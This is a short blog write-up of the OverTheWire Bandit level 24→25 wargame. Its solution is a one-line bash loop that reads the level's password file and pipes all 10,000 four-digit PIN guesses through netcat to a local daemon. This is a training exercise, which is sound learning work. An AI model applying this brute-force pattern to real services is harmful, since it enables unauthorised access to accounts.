---
layout: post
title: "Bandit Level 24 → 25"
slug: level24
categories: [overthewire, bandit]
tags: [overthewire, bandit, brute-force]
date: 2026-10-25
description: "A daemon on port 30002 wants the current password plus a four-digit pin."
---
## Goal

A daemon on port 30002 wants the current password plus a four-digit pin.

## Solution

```bash
for i in {0000..9999}; do echo "$(cat /etc/bandit_pass/bandit24) $i"; done | nc localhost 30002
```

## What it teaches

Ten thousand guesses is a small search space. Send them all in one connection and filter the output.
